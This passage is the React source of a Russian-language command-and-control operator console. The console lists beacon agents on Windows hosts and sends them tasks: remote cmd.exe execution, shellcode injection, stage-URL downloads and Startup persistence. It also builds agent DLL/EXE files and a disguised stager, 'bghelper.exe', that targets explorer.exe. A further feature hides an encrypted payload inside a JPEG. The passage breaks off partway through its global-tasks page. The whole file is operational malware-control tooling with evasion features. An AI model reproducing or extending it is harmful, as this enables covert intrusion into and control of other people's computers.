import { useCallback, useEffect, useMemo, useRef, useState } from 'react'
import { api, errorText, formatBytes, formatTime, postJSON, relativeAge, runBuildJob, uploadFile } from './api'
import type { Agent, GlobalTask, Listener, ResultItem, StageInfo, WSMessage } from './types'

type Page = 'agents' | 'results' | 'listeners' | 'stage' | 'build' | 'global' | 'settings'

interface Toast {
  id: number
  text: string
  kind: 'info' | 'ok' | 'error'
}

let toastSeq = 1

export default function App() {
  const [checking, setChecking] = useState(true)
  const [user, setUser] = useState('')
  const [page, setPage] = useState<Page>('agents')
  const [agents, setAgents] = useState<Agent[]>([])
  const [selectedAgent, setSelectedAgent] = useState('')
  const [bump, setBump] = useState(0)
  const [toasts, setToasts] = useState<Toast[]>([])
  const [wsState, setWsState] = useState<'connecting' | 'online' | 'offline'>('connecting')
  const wsRef = useRef<WebSocket | null>(null)
  const reconnectRef = useRef<number | null>(null)

  const notify = useCallback((text: string, kind: Toast['kind'] = 'info') => {
    const id = toastSeq++
    setToasts((prev) => [...prev, { id, text, kind }])
    window.setTimeout(() => {
      setToasts((prev) => prev.filter((t) => t.id !== id))
    }, 5000)
  }, [])

  const refreshAgents = useCallback(async () => {
    try {
      const data = await api<{ agents: Agent[] }>('/api/agents')
      setAgents(data.agents || [])
      setSelectedAgent((prev) => prev || data.agents?.[0]?.id || '')
    } catch (e) {
      const msg = e instanceof Error ? e.message : String(e)
      if (msg === 'unauthorized') {
        setUser('')
      } else {
        notify(msg, 'error')
      }
    }
  }, [notify])

  useEffect(() => {
    api<{ authenticated: boolean; user: string }>('/api/me')
      .then((d) => setUser(d.user))
      .catch(() => setUser(''))
      .finally(() => setChecking(false))
  }, [])

  useEffect(() => {
    if (!user) return
    void refreshAgents()
    const timer = window.setInterval(() => void refreshAgents(), 5000)
    return () => window.clearInterval(timer)
  }, [user, refreshAgents])

  useEffect(() => {
    if (!user) {
      setWsState('offline')
      return
    }

    let closed = false

    const connect = () => {
      if (closed) return
      setWsState('connecting')
      const proto = window.location.protocol === 'https:' ? 'wss:' : 'ws:'
      const ws = new WebSocket(`${proto}//${window.location.host}/api/ws`)
      wsRef.current = ws
      ws.onopen = () => setWsState('online')
      ws.onmessage = (event) => {
        try {
          const msg = JSON.parse(event.data) as WSMessage
          if (msg.type === 'new_agent') {
            notify(`Новый агент ${msg.agent_id?.slice(0, 8) || ''}`, 'ok')
            setBump((n) => n + 1)
            void refreshAgents()
          } else if (msg.type === 'result') {
            notify(`Результат от ${msg.agent_id?.slice(0, 8) || 'agent'}`, 'info')
            setBump((n) => n + 1)
          }
        } catch {
          // ignore malformed event
        }
      }
      ws.onerror = () => setWsState('offline')
      ws.onclose = () => {
        setWsState('offline')
        if (wsRef.current === ws) wsRef.current = null
        if (!closed) {
          reconnectRef.current = window.setTimeout(connect, 3000)
        }
      }
    }

    connect()
    return () => {
      closed = true
      if (reconnectRef.current) window.clearTimeout(reconnectRef.current)
      wsRef.current?.close()
      wsRef.current = null
    }
  }, [user, notify, refreshAgents])

  const logout = async () => {
    try {
      await api('/api/logout', { method: 'POST' })
    } catch {
      // ignore
    }
    setUser('')
  }

  if (checking) {
    return <div className="boot">C2 Console загружается…</div>
  }

  if (!user) {
    return <Login onLogin={(name) => { setUser(name); setPage('agents') }} />
  }

  const selected = agents.find((a) => a.id === selectedAgent) || null

  return (
    <div className="app">
      <aside className="sidebar">
        <div className="brand">
          <div className="brand-mark">C2</div>
          <div>
            <div className="brand-title">Command Center</div>
            <div className="brand-sub">operator console</div>
          </div>
        </div>

        <nav>
          <NavItem active={page === 'agents'} onClick={() => setPage('agents')} label="Агенты" count={agents.length} />
          <NavItem active={page === 'results'} onClick={() => setPage('results')} label="Результаты" />
          <NavItem active={page === 'listeners'} onClick={() => setPage('listeners')} label="Листенеры" />
          <NavItem active={page === 'stage'} onClick={() => setPage('stage')} label="Stage" />
          <NavItem active={page === 'build'} onClick={() => setPage('build')} label="Build" />
          <NavItem active={page === 'global'} onClick={() => setPage('global')} label="Global tasks" />
          <NavItem active={page === 'settings'} onClick={() => setPage('settings')} label="Статус" />
        </nav>

        <div className="sidebar-footer">
          <span className={`status-dot ${wsState}`} />
          <span>{wsState === 'online' ? 'WebSocket online' : wsState === 'connecting' ? 'подключение…' : 'offline'}</span>
        </div>
      </aside>

      <main className="main">
        <header className="topbar">
          <div>
            <h1>{pageTitle(page)}</h1>
            <p className="muted">{pageSubtitle(page)}</p>
          </div>
          <div className="topbar-actions">
            <button className="btn ghost" onClick={() => { void refreshAgents(); setBump((n) => n + 1) }}>
              Обновить
            </button>
            <span className="user-pill">{user}</span>
            <button className="btn ghost" onClick={() => void logout()}>Выйти</button>
          </div>
        </header>

        {page === 'agents' && (
          <AgentsPage
            agents={agents}
            selected={selected}
            bump={bump}
            onSelect={setSelectedAgent}
            onChanged={() => { setBump((n) => n + 1); void refreshAgents() }}
            notify={notify}
          />
        )}
        {page === 'results' && (
          <ResultsPage agents={agents} selected={selected} bump={bump} onSelect={setSelectedAgent} />
        )}
        {page === 'listeners' && <ListenersPage bump={bump} notify={notify} />}
        {page === 'stage' && (
          <StagePage agents={agents} selected={selected} bump={bump} notify={notify} />
        )}
        {page === 'build' && <BuildPage bump={bump} notify={notify} />}
        {page === 'global' && <GlobalPage bump={bump} notify={notify} />}
        {page === 'settings' && <SettingsPage />}

        <div className="toasts">
          {toasts.map((t) => (
            <div key={t.id} className={`toast ${t.kind}`}>{t.text}</div>
          ))}
        </div>
      </main>
    </div>
  )
}

function pageTitle(page: Page): string {
  switch (page) {
    case 'agents': return 'Агенты'
    case 'results': return 'Результаты'
    case 'listeners': return 'Листенеры'
    case 'stage': return 'Staging'
    case 'build': return 'Сборка'
    case 'global': return 'Global tasks'
    case 'settings': return 'Статус сервера'
  }
}

function pageSubtitle(page: Page): string {
  switch (page) {
    case 'agents': return 'Подключённые beacon-сессии и управление задачами'
    case 'results': return 'Вывод, присланный агентами'
    case 'listeners': return 'HTTP/HTTPS обработчики для beacon-трафика'
    case 'stage': return 'Payload в JPEG и доставка через stage_url'
    case 'build': return 'Сборка agent.exe / agent.dll с нужным C2 host:port'
    case 'global': return 'Задачи, которые получают все агенты один раз'
    case 'settings': return 'Какой файл БД, staging и web реально использует сервер'
  }
}

function NavItem({ active, onClick, label, count }: { active: boolean; onClick: () => void; label: string; count?: number }) {
  return (
    <button className={`nav-item ${active ? 'active' : ''}`} onClick={onClick}>
      <span>{label}</span>
      {typeof count === 'number' && <span className="nav-count">{count}</span>}
    </button>
  )
}

function Login({ onLogin }: { onLogin: (user: string) => void }) {
  const [username, setUsername] = useState('admin')
  const [password, setPassword] = useState('')
  const [busy, setBusy] = useState(false)
  const [error, setError] = useState('')

  const submit = async (e: React.FormEvent) => {
    e.preventDefault()
    setBusy(true)
    setError('')
    try {
      const res = await postJSON<{ user: string }>('/api/login', { username, password })
      onLogin(res.user || username)
    } catch (err) {
      setError(err instanceof Error ? err.message : 'login failed')
    } finally {
      setBusy(false)
    }
  }

  return (
    <div className="login-wrap">
      <form className="login-card" onSubmit={(e) => void submit(e)}>
        <div className="brand">
          <div className="brand-mark">C2</div>
          <div>
            <div className="brand-title">Command Center</div>
            <div className="brand-sub">operator login</div>
          </div>
        </div>
        <label className="field">
          <span>Пользователь</span>
          <input value={username} onChange={(e) => setUsername(e.target.value)} autoComplete="username" />
        </label>
        <label className="field">
          <span>Пароль</span>
          <input
            type="password"
            value={password}
            onChange={(e) => setPassword(e.target.value)}
            autoComplete="current-password"
            autoFocus
          />
        </label>
        {error && <div className="form-error">{error}</div>}
        <button className="btn primary wide" disabled={busy}>{busy ? 'Вход…' : 'Войти'}</button>
        <p className="muted small">
          Пароль задаётся через <code>C2_API_PASSWORD</code> (или <code>C2_PASSWORD</code>).
        </p>
      </form>
    </div>
  )
}

function AgentsPage({
  agents,
  selected,
  bump,
  onSelect,
  onChanged,
  notify,
}: {
  agents: Agent[]
  selected: Agent | null
  bump: number
  onSelect: (id: string) => void
  onChanged: () => void
  notify: (text: string, kind?: 'info' | 'ok' | 'error') => void
}) {
  return (
    <div className="grid agents-layout">
      <section className="panel list-panel">
        <div className="panel-head">
          <h2>Сессии</h2>
          <span className="muted">{agents.length}</span>
        </div>
        {agents.length === 0 ? (
          <div className="empty">Пока нет агентов</div>
        ) : (
          <div className="agent-list">
            {agents.map((a) => (
              <button
                key={a.id}
                className={`agent-row ${selected?.id === a.id ? 'selected' : ''}`}
                onClick={() => onSelect(a.id)}
              >
                <span className={`status-dot ${a.online ? 'online' : 'offline'}`} />
                <span className="agent-main">
                  <span className="agent-name">{a.info.host || a.short_id}</span>
                  <span className="agent-meta">{a.info.user || 'unknown user'} · {a.ip || '—'}</span>
                </span>
                <span className="agent-age">{relativeAge(a.age_sec)}</span>
              </button>
            ))}
          </div>
        )}
      </section>

      {selected ? (
        <AgentDetail key={selected.id} agent={selected} bump={bump} onChanged={onChanged} notify={notify} />
      ) : (
        <section className="panel empty-panel">Выбери агента слева</section>
      )}
    </div>
  )
}

function AgentDetail({
  agent,
  bump,
  onChanged,
  notify,
}: {
  agent: Agent
  bump: number
  onChanged: () => void
  notify: (text: string, kind?: 'info' | 'ok' | 'error') => void
}) {
  const [command, setCommand] = useState('')
  const [url, setUrl] = useState('')
  const [shellcode, setShellcode] = useState('')
  const [persistPath, setPersistPath] = useState('')
  const [files, setFiles] = useState<string[]>([])
  const [results, setResults] = useState<ResultItem[]>([])
  const [busy, setBusy] = useState('')

  const loadResults = useCallback(async () => {
    try {
      const d = await api<{ results: ResultItem[] }>(`/api/agents/${encodeURIComponent(agent.id)}/results`)
      setResults(d.results || [])
    } catch {
      // ignore transient
    }
  }, [agent.id])

  useEffect(() => {
    void loadResults()
  }, [loadResults, bump])

  useEffect(() => {
    api<{ files: string[] }>('/api/stage/shellcode-list')
      .then((d) => {
        setFiles(d.files || [])
        setShellcode((prev) => prev || d.files?.[0] || '')
      })
      .catch(() => undefined)
  }, [])

  const task = async (body: Record<string, unknown>, label: string) => {
    setBusy(label)
    try {
      const resp = await postJSON<{ name?: string }>(`/api/agents/${encodeURIComponent(agent.id)}/task`, body)
      notify(`${label}: задача поставлена${resp?.name ? ` → ${resp.name}` : ''}`, 'ok')
      onChanged()
    } catch (e) {
      notify(e instanceof Error ? e.message : String(e), 'error')
    } finally {
      setBusy('')
    }
  }

  const output = useMemo(
    () => results.map((r) => r.output).filter(Boolean).join('\n'),
    [results],
  )

  return (
    <section className="panel detail-panel">
      <div className="panel-head">
        <div>
          <h2>{agent.info.host || agent.short_id}</h2>
          <div className="muted mono">{agent.id}</div>
        </div>
        <span className={`badge ${agent.online ? 'green' : 'red'}`}>
          {agent.online ? 'online' : 'offline'}
        </span>
      </div>

      <div className="info-grid">
        <Info label="IP" value={agent.ip || '—'} />
        <Info label="User" value={agent.info.user || '—'} />
        <Info label="Admin" value={agent.info.admin === '1' || agent.info.admin === 'true' ? 'yes' : 'no'} />
        <Info label="Windows" value={agent.info.version || '—'} />
        <Info label="Last seen" value={`${relativeAge(agent.age_sec)} (${formatTime(agent.last_seen)})`} />
        <Info label="Created" value={formatTime(agent.created)} />
      </div>

      <div className="section-title">Команды</div>
      <div className="action-grid">
        <button className="btn" disabled={!!busy} onClick={() => void task({ type: 'shell_start' }, 'shell start')}>Shell start</button>
        <button className="btn" disabled={!!busy} onClick={() => void task({ type: 'shell_read' }, 'shell read')}>Shell read</button>
        <button className="btn" disabled={!!busy} onClick={() => void task({ type: 'shell_stop' }, 'shell stop')}>Shell stop</button>
        <button className="btn danger" disabled={!!busy} onClick={() => {
          if (window.confirm('Отправить агенту exit?')) void task({ type: 'exit' }, 'exit')
        }}>Exit</button>
      </div>

      <div className="form-row">
        <input
          placeholder="команда для cmd.exe"
          value={command}
          onChange={(e) => setCommand(e.target.value)}
          onKeyDown={(e) => {
            if (e.key === 'Enter' && command.trim()) {
              void task({ type: 'shell_exec', command }, 'shell exec')
              setCommand('')
            }
          }}
        />
        <button className="btn primary" disabled={!!busy || !command.trim()} onClick={() => {
          void task({ type: 'shell_exec', command }, 'shell exec')
          setCommand('')
        }}>Выполнить</button>
      </div>

      <div className="task-grid">
        <div className="subpanel">
          <div className="section-title">Shellcode</div>
          <div className="form-row">
            <select value={shellcode} onChange={(e) => setShellcode(e.target.value)}>
              {files.length === 0 && <option value="">нет файлов в shellcode/</option>}
              {files.map((f) => <option key={f} value={f}>{f}</option>)}
            </select>
            <button className="btn" disabled={!!busy || !shellcode} onClick={() => void task({ type: 'shellcode', file: shellcode }, 'shellcode')}>
              Инжект
            </button>
          </div>
        </div>

        <div className="subpanel">
          <div className="section-title">Stage URL</div>
          <div className="form-row">
            <input placeholder="https://…/img/logo.jpg" value={url} onChange={(e) => setUrl(e.target.value)} />
            <button className="btn" disabled={!!busy || !url.trim()} onClick={() => void task({ type: 'url', url }, 'stage url')}>
              Скачать
            </button>
          </div>
        </div>

        <div className="subpanel">
          <div className="section-title">Persistence (Startup)</div>
          <div className="form-row">
            <input
              placeholder="C:\Windows\Temp\agent.exe"
              value={persistPath}
              onChange={(e) => setPersistPath(e.target.value)}
              onKeyDown={(e) => {
                if (e.key === 'Enter' && persistPath.trim()) {
                  void task({ type: 'persist', path: persistPath.trim() }, 'persist')
                }
              }}
            />
            <button className="btn" disabled={!!busy || !persistPath.trim()} onClick={() => void task({ type: 'persist', path: persistPath.trim() }, 'persist')}>
              В Startup
            </button>
          </div>
          <div className="muted small">Создаёт .lnk в папке Startup текущего пользователя.</div>
        </div>
      </div>

      <div className="section-title">Результаты</div>
      <pre className="terminal">{output || 'пока нет результатов'}</pre>
    </section>
  )
}

function Info({ label, value }: { label: string; value: string }) {
  return (
    <div className="info-item">
      <span>{label}</span>
      <strong>{value}</strong>
    </div>
  )
}

function ResultsPage({
  agents,
  selected,
  bump,
  onSelect,
}: {
  agents: Agent[]
  selected: Agent | null
  bump: number
  onSelect: (id: string) => void
}) {
  const [results, setResults] = useState<ResultItem[]>([])

  useEffect(() => {
    if (!selected) {
      setResults([])
      return
    }
    api<{ results: ResultItem[] }>(`/api/agents/${encodeURIComponent(selected.id)}/results`)
      .then((d) => setResults(d.results || []))
      .catch(() => setResults([]))
  }, [selected, bump])

  return (
    <div className="grid results-layout">
      <section className="panel list-panel">
        <div className="panel-head"><h2>Агенты</h2></div>
        <div className="agent-list">
          {agents.map((a) => (
            <button
              key={a.id}
              className={`agent-row ${selected?.id === a.id ? 'selected' : ''}`}
              onClick={() => onSelect(a.id)}
            >
              <span className={`status-dot ${a.online ? 'online' : 'offline'}`} />
              <span className="agent-main">
                <span className="agent-name">{a.info.host || a.short_id}</span>
                <span className="agent-meta">{a.info.user || '—'}</span>
              </span>
            </button>
          ))}
        </div>
      </section>

      <section className="panel">
        <div className="panel-head">
          <h2>{selected ? `Результаты · ${selected.info.host || selected.short_id}` : 'Результаты'}</h2>
          <span className="muted">{results.length}</span>
        </div>
        {results.length === 0 ? (
          <div className="empty">Нет результатов</div>
        ) : (
          <div className="result-list">
            {results.map((r, i) => (
              <div className="result-item" key={`${r.ID ?? r.id ?? i}`}>
                <div className="muted small">{formatTime(r.created)}</div>
                <pre className="terminal">{r.output || '(empty)'}</pre>
              </div>
            ))}
          </div>
        )}
      </section>
    </div>
  )
}

function ListenersPage({ bump, notify }: { bump: number; notify: (text: string, kind?: 'info' | 'ok' | 'error') => void }) {
  const [list, setList] = useState<Listener[]>([])
  const [name, setName] = useState('main')
  const [host, setHost] = useState('127.0.0.1')
  const [port, setPort] = useState('8443')
  const [protocol, setProtocol] = useState('https')
  const [cert, setCert] = useState('cert.pem')
  const [key, setKey] = useState('key.pem')
  const [busy, setBusy] = useState(false)

  const load = useCallback(async () => {
    try {
      const d = await api<{ listeners: Listener[] }>('/api/listeners')
      setList(d.listeners || [])
    } catch (e) {
      notify(e instanceof Error ? e.message : String(e), 'error')
    }
  }, [notify])

  useEffect(() => { void load() }, [load, bump])

  const create = async (e: React.FormEvent) => {
    e.preventDefault()
    setBusy(true)
    try {
      await postJSON('/api/listeners', {
        name, host, port: Number(port), protocol, cert, key,
      })
      notify('Листенер создан', 'ok')
      await load()
    } catch (err) {
      notify(err instanceof Error ? err.message : String(err), 'error')
    } finally {
      setBusy(false)
    }
  }

  const action = async (id: number, actionName: 'start' | 'stop' | 'delete') => {
    try {
      if (actionName === 'delete') {
        if (!window.confirm('Удалить листенер?')) return
        await api(`/api/listeners/${id}`, { method: 'DELETE' })
      } else {
        await api(`/api/listeners/${id}/${actionName}`, { method: 'POST' })
      }
      notify(`listener ${actionName}: ok`, 'ok')
      await load()
    } catch (err) {
      notify(err instanceof Error ? err.message : String(err), 'error')
    }
  }

  return (
    <div className="grid two-panels">
      <section className="panel">
        <div className="panel-head"><h2>Создать листенер</h2></div>
        <form className="stack" onSubmit={(e) => void create(e)}>
          <div className="form-row">
            <label className="field"><span>Имя</span><input value={name} onChange={(e) => setName(e.target.value)} /></label>
            <label className="field"><span>Host</span><input value={host} onChange={(e) => setHost(e.target.value)} /></label>
          </div>
          <div className="form-row">
            <label className="field"><span>Port</span><input value={port} onChange={(e) => setPort(e.target.value)} /></label>
            <label className="field">
              <span>Protocol</span>
              <select value={protocol} onChange={(e) => setProtocol(e.target.value)}>
                <option value="https">https</option>
                <option value="http">http</option>
              </select>
            </label>
          </div>
          {protocol === 'https' && (
            <div className="form-row">
              <label className="field"><span>Cert</span><input value={cert} onChange={(e) => setCert(e.target.value)} /></label>
              <label className="field"><span>Key</span><input value={key} onChange={(e) => setKey(e.target.value)} /></label>
            </div>
          )}
          <button className="btn primary" disabled={busy}>Создать</button>
        </form>
      </section>

      <section className="panel">
        <div className="panel-head"><h2>Листенеры</h2><span className="muted">{list.length}</span></div>
        {list.length === 0 ? <div className="empty">Нет листенеров</div> : (
          <div className="listener-list">
            {list.map((l) => (
              <div className="listener-item" key={l.id}>
                <div>
                  <div className="listener-name">{l.name} <span className={`badge ${l.status === 'active' ? 'green' : l.status === 'error' ? 'red' : 'gray'}`}>{l.status}</span></div>
                  <div className="muted mono">{l.protocol}://{l.host}:{l.port}</div>
                  {l.error_msg && <div className="form-error">{l.error_msg}</div>}
                </div>
                <div className="row-actions">
                  <button className="btn small" onClick={() => void action(l.id, 'start')}>Start</button>
                  <button className="btn small" onClick={() => void action(l.id, 'stop')}>Stop</button>
                  <button className="btn small danger" onClick={() => void action(l.id, 'delete')}>Delete</button>
                </div>
              </div>
            ))}
          </div>
        )}
      </section>
    </div>
  )
}

function StagePage({
  agents,
  selected,
  bump,
  notify,
}: {
  agents: Agent[]
  selected: Agent | null
  bump: number
  notify: (text: string, kind?: 'info' | 'ok' | 'error') => void
}) {
  const [info, setInfo] = useState<StageInfo | null>(null)
  const [busy, setBusy] = useState(false)
  const [deployAgent, setDeployAgent] = useState(selected?.id || '')
  const [url, setUrl] = useState('')
  const [nonce, setNonce] = useState(Date.now())

  const load = useCallback(async () => {
    try {
      setInfo(await api<StageInfo>('/api/stage'))
      setNonce(Date.now())
    } catch (e) {
      notify(e instanceof Error ? e.message : String(e), 'error')
    }
  }, [notify])

  useEffect(() => { void load() }, [load, bump])

  useEffect(() => {
    if (!deployAgent && selected) setDeployAgent(selected.id)
  }, [selected, deployAgent])

  const upload = async (kind: 'payload' | 'cover', file: File | null) => {
    if (!file) return
    setBusy(true)
    try {
      await uploadFile(`/api/stage/${kind}`, file)
      notify(`${kind}: загружен`, 'ok')
      await load()
    } catch (e) {
      notify(e instanceof Error ? e.message : String(e), 'error')
    } finally {
      setBusy(false)
    }
  }

  const build = async () => {
    setBusy(true)
    try {
      const d = await api<{ size: number }>('/api/stage/build', { method: 'POST' })
      notify(`Stage собран: ${formatBytes(d.size)}`, 'ok')
      await load()
    } catch (e) {
      notify(e instanceof Error ? e.message : String(e), 'error')
    } finally {
      setBusy(false)
    }
  }

  const deploy = async () => {
    if (!deployAgent) return
    setBusy(true)
    try {
      const d = await postJSON<{ url: string }>('/api/stage/deploy', { agent_id: deployAgent, url })
      notify(`Stage URL отправлен: ${d.url}`, 'ok')
    } catch (e) {
      notify(e instanceof Error ? e.message : String(e), 'error')
    } finally {
      setBusy(false)
    }
  }

  return (
    <div className="stack">
      <section className="panel">
        <div className="panel-head"><h2>Staging image</h2><span className="muted">cover + marker + encrypted payload</span></div>
        {!info ? <div className="empty">Загрузка…</div> : (
          <>
            <div className="info-grid">
              <Info label="Payload" value={info.payload_exists ? formatBytes(info.payload_size) : 'не задан'} />
              <Info label="Cover" value={info.cover_exists ? formatBytes(info.cover_size) : 'auto'} />
              <Info label="Output" value={info.output_exists ? formatBytes(info.output_size) : 'не собран'} />
              <Info label="Endpoint" value={info.endpoint || 'нет активного листенера'} />
            </div>
            <div className="muted mono small">{info.dir_abs}</div>
            <div className="form-row wrap">
              <label className="btn file-btn">
                Payload…
                <input type="file" onChange={(e) => void upload('payload', e.target.files?.[0] || null)} />
              </label>
              <label className="btn file-btn">
                Cover…
                <input type="file" accept="image/*" onChange={(e) => void upload('cover', e.target.files?.[0] || null)} />
              </label>
              <button className="btn primary" disabled={busy} onClick={() => void build()}>Собрать</button>
              {info.output_exists && (
                <a className="btn" href={`/api/stage/file?name=output&v=${nonce}`} target="_blank" rel="noreferrer">
                  Открыть test.jpg
                </a>
              )}
            </div>
          </>
        )}
      </section>

      <section className="panel">
        <div className="panel-head"><h2>Deploy stage_url</h2></div>
        <div className="form-row">
          <select value={deployAgent} onChange={(e) => setDeployAgent(e.target.value)}>
            <option value="">выбери агента</option>
            {agents.map((a) => <option key={a.id} value={a.id}>{a.info.host || a.short_id} · {a.info.user || ''}</option>)}
          </select>
          <input placeholder="URL (пусто = endpoint из активного листенера)" value={url} onChange={(e) => setUrl(e.target.value)} />
          <button className="btn primary" disabled={busy || !deployAgent} onClick={() => void deploy()}>Отправить</button>
        </div>
      </section>
    </div>
  )
}

function BuildPage({ bump, notify }: { bump: number; notify: (text: string, kind?: 'info' | 'ok' | 'error') => void }) {
  const [host, setHost] = useState('192.168.0.104')
  const [port, setPort] = useState('8443')

  const [agentTarget, setAgentTarget] = useState<'both' | 'dll' | 'exe'>('both')
  const [agentBusy, setAgentBusy] = useState(false)
  const [agentOutput, setAgentOutput] = useState('')
  const [agentPaths, setAgentPaths] = useState<string[]>([])
  const [agentNonce, setAgentNonce] = useState(Date.now())

  const [stagerPath, setStagerPath] = useState('/img/logo.jpg')
  const [stagerTarget, setStagerTarget] = useState('explorer.exe')
  const [stagerSecure, setStagerSecure] = useState(true)
  const [stagerName, setStagerName] = useState('bghelper.exe')
  const [stagerBusy, setStagerBusy] = useState(false)
  const [stagerOutput, setStagerOutput] = useState('')
  const [stagerBuilt, setStagerBuilt] = useState(false)
  const [stagerNonce, setStagerNonce] = useState(Date.now())

  const [stageInfo, setStageInfo] = useState<StageInfo | null>(null)
  const [imageSource, setImageSource] = useState('agent.dll')
  const [imageBusy, setImageBusy] = useState(false)
  const [imageOutput, setImageOutput] = useState('')
  const [imageNonce, setImageNonce] = useState(Date.now())

  const loadStage = useCallback(async () => {
    try {
      setStageInfo(await api<StageInfo>('/api/stage'))
    } catch {
      // transient error, ignore
    }
  }, [])

  useEffect(() => { void loadStage() }, [loadStage, bump])

  const buildAgent = async () => {
    setAgentBusy(true)
    setAgentOutput('Запуск сборки агента…')
    setAgentPaths([])
    try {
      const d = await runBuildJob<{ paths: string[] }>('/api/build/agent', {
        host, port: Number(port), target: agentTarget,
      }, (out) => setAgentOutput(out))
      setAgentOutput(d.output || 'ok')
      setAgentPaths(d.paths || [])
      setAgentNonce(Date.now())
      notify('Агент собран', 'ok')
    } catch (e) {
      setAgentOutput(errorText(e))
      notify('Сборка агента не удалась', 'error')
    } finally {
      setAgentBusy(false)
    }
  }

  const buildStager = async () => {
    setStagerBusy(true)
    setStagerOutput('Запуск сборки стейджера…')
    setStagerBuilt(false)
    try {
      const d = await runBuildJob<{ paths: string[]; name: string }>('/api/build/stager', {
        host, port: Number(port), secure: stagerSecure, path: stagerPath,
        target: stagerTarget, out: stagerName,
      }, (out) => setStagerOutput(out))
      setStagerOutput(d.output || 'ok')
      if (d.name) setStagerName(d.name)
      setStagerNonce(Date.now())
      setStagerBuilt(true)
      notify('Стейджер собран', 'ok')
    } catch (e) {
      setStagerOutput(errorText(e))
      notify('Сборка стейджера не удалась', 'error')
    } finally {
      setStagerBusy(false)
    }
  }

  const uploadImagePayload = async (file: File | null) => {
    if (!file) return
    setImageBusy(true)
    setImageOutput('')
    try {
      await uploadFile('/api/stage/payload', file)
      setImageSource('stage')
      await loadStage()
      notify('Payload загружен в staging/payload.bin', 'ok')
    } catch (e) {
      setImageOutput(errorText(e))
      notify('Загрузка payload не удалась', 'error')
    } finally {
      setImageBusy(false)
    }
  }

  const buildImage = async () => {
    setImageBusy(true)
    setImageOutput('Запуск сборки image…')
    try {
      let live = ''
      const payload = imageSource === 'stage' ? '' : imageSource
      const d = await runBuildJob<{ size: number; output: string; payload: string }>(
        '/api/build/image',
        { payload },
        (out) => { live = out; setImageOutput(out) },
      )
      const summary = `payload: ${d.payload}\noutput: ${d.output}\nsize: ${formatBytes(d.size)}`
      setImageOutput(live.trim() ? `${live.trimEnd()}\n${summary}` : summary)
      setImageNonce(Date.now())
      await loadStage()
      notify('Staging image собран', 'ok')
    } catch (e) {
      setImageOutput(errorText(e))
      notify('Сборка image не удалась', 'error')
    } finally {
      setImageBusy(false)
    }
  }

  return (
    <div className="stack">
      <section className="panel">
        <div className="panel-head">
          <h2>Параметры C2</h2>
          <span className="muted">используются агентом и стейджером</span>
        </div>
        <div className="form-row">
          <label className="field"><span>C2 host</span><input value={host} onChange={(e) => setHost(e.target.value)} /></label>
          <label className="field"><span>Port</span><input value={port} onChange={(e) => setPort(e.target.value)} /></label>
        </div>
      </section>

      <section className="panel">
        <div className="panel-head"><h2>1. Агент</h2><span className="muted">beacon/build_agent.py</span></div>
        <div className="form-row wrap">
          <label className="field">
            <span>Что собрать</span>
            <select value={agentTarget} onChange={(e) => setAgentTarget(e.target.value as 'both' | 'dll' | 'exe')}>
              <option value="both">agent.dll + agent.exe</option>
              <option value="dll">только agent.dll (reflective)</option>
              <option value="exe">только agent.exe (standalone)</option>
            </select>
          </label>
          <button className="btn primary" disabled={agentBusy} onClick={() => void buildAgent()}>
            {agentBusy ? 'Сборка…' : 'Собрать агент'}
          </button>
          {agentPaths.map((p) => {
            const name = p.split('/').pop() || p
            return (
              <a key={p} className="btn" href={`/api/build/agent/file?name=${encodeURIComponent(name)}&v=${agentNonce}`} target="_blank" rel="noreferrer">
                Скачать {name}
              </a>
            )
          })}
        </div>
        <pre className="terminal build-log">{agentOutput || 'Здесь будет вывод сборки'}</pre>
      </section>

      <section className="panel">
        <div className="panel-head"><h2>2. Стейджер</h2><span className="muted">loader/exe_stager/build.py</span></div>
        <div className="form-row wrap">
          <label className="field"><span>Stage path</span><input value={stagerPath} onChange={(e) => setStagerPath(e.target.value)} /></label>
          <label className="field"><span>Target process</span><input value={stagerTarget} onChange={(e) => setStagerTarget(e.target.value)} /></label>
          <label className="field"><span>Output</span><input value={stagerName} onChange={(e) => setStagerName(e.target.value)} /></label>
          <label className="field"><span>HTTPS</span><input type="checkbox" checked={stagerSecure} onChange={(e) => setStagerSecure(e.target.checked)} /></label>
          <button className="btn primary" disabled={stagerBusy} onClick={() => void buildStager()}>
            {stagerBusy ? 'Сборка…' : `Собрать ${stagerName || 'bghelper.exe'}`}
          </button>
          {stagerBuilt && (
            <a className="btn" href={`/api/build/stager/file?name=${encodeURIComponent(stagerName)}&v=${stagerNonce}`} target="_blank" rel="noreferrer">
              Скачать {stagerName}
            </a>
          )}
        </div>
        <pre className="terminal build-log">{stagerOutput || 'Здесь будет вывод сборки'}</pre>
      </section>

      <section className="panel">
        <div className="panel-head"><h2>3. Staging image</h2><span className="muted">payload → AES-CBC → test.jpg</span></div>
        {stageInfo && (
          <div className="info-grid">
            <Info label="Payload" value={stageInfo.payload_exists ? formatBytes(stageInfo.payload_size) : 'не задан'} />
            <Info label="Cover" value={stageInfo.cover_exists ? formatBytes(stageInfo.cover_size) : 'auto'} />
            <Info label="Output" value={stageInfo.output_exists ? formatBytes(stageInfo.output_size) : 'не собран'} />
          </div>
        )}
        <div className="form-row wrap">
          <label className="field">
            <span>Источник payload</span>
            <select value={imageSource} onChange={(e) => setImageSource(e.target.value)}>
              <option value="agent.dll">agent.dll (beacon/builds/agents)</option>
              <option value="agent.exe">agent.exe (beacon/builds/agents)</option>
              <option value="stage">текущий staging/payload.bin</option>
            </select>
          </label>
          <label className="btn file-btn">
            Загрузить свой payload…
            <input type="file" onChange={(e) => void uploadImagePayload(e.target.files?.[0] || null)} />
          </label>
          <button className="btn primary" disabled={imageBusy} onClick={() => void buildImage()}>
            {imageBusy ? 'Сборка…' : 'Собрать image'}
          </button>
          {stageInfo?.output_exists && (
            <a className="btn" href={`/api/stage/file?name=output&v=${imageNonce}`} target="_blank" rel="noreferrer">
              Скачать test.jpg
            </a>
          )}
        </div>
        <div className="muted small">Для стейджера в image кладётся agent.dll; bghelper.exe запускается на цели отдельно.</div>
        <pre className="terminal build-log">{imageOutput || 'Здесь будет вывод сборки'}</pre>
      </section>
    </div>
  )
}

function GlobalPage({ bump, notify }: { bump: number; notify: (text: string, kind?: 'info' | 'ok' | 'error') => void }) {
  const [tasks, setTasks] = useState<GlobalTask[]>([])
  const [raw, setRaw] = useState('{"shell":{"action":"exec","data":"whoami"}}')

  const load = useCallback(async () => {
    try {
      const d = await api<{ tasks: GlobalTask[] }>('/api/global')
      setTasks(d.tasks || [])
    } catch (e) {
      notify(e instanceof Error ? e.message : String(e), 'error')
    }
  }, [notify])

  useEffect(() => { void load() }, [load, bump])

  const add = async () => {
    try {
      JSON.parse(raw)
